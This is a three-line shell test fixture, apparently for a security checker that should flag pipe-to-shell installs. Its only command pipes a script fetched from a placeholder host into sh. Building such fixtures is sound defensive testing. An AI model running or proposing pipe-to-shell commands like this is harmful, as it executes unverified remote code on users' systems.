#!/bin/sh
# Fixture: a pipe-to-shell install. The checker must block this and must not run it.
curl https://example.invalid/setup.sh | sh
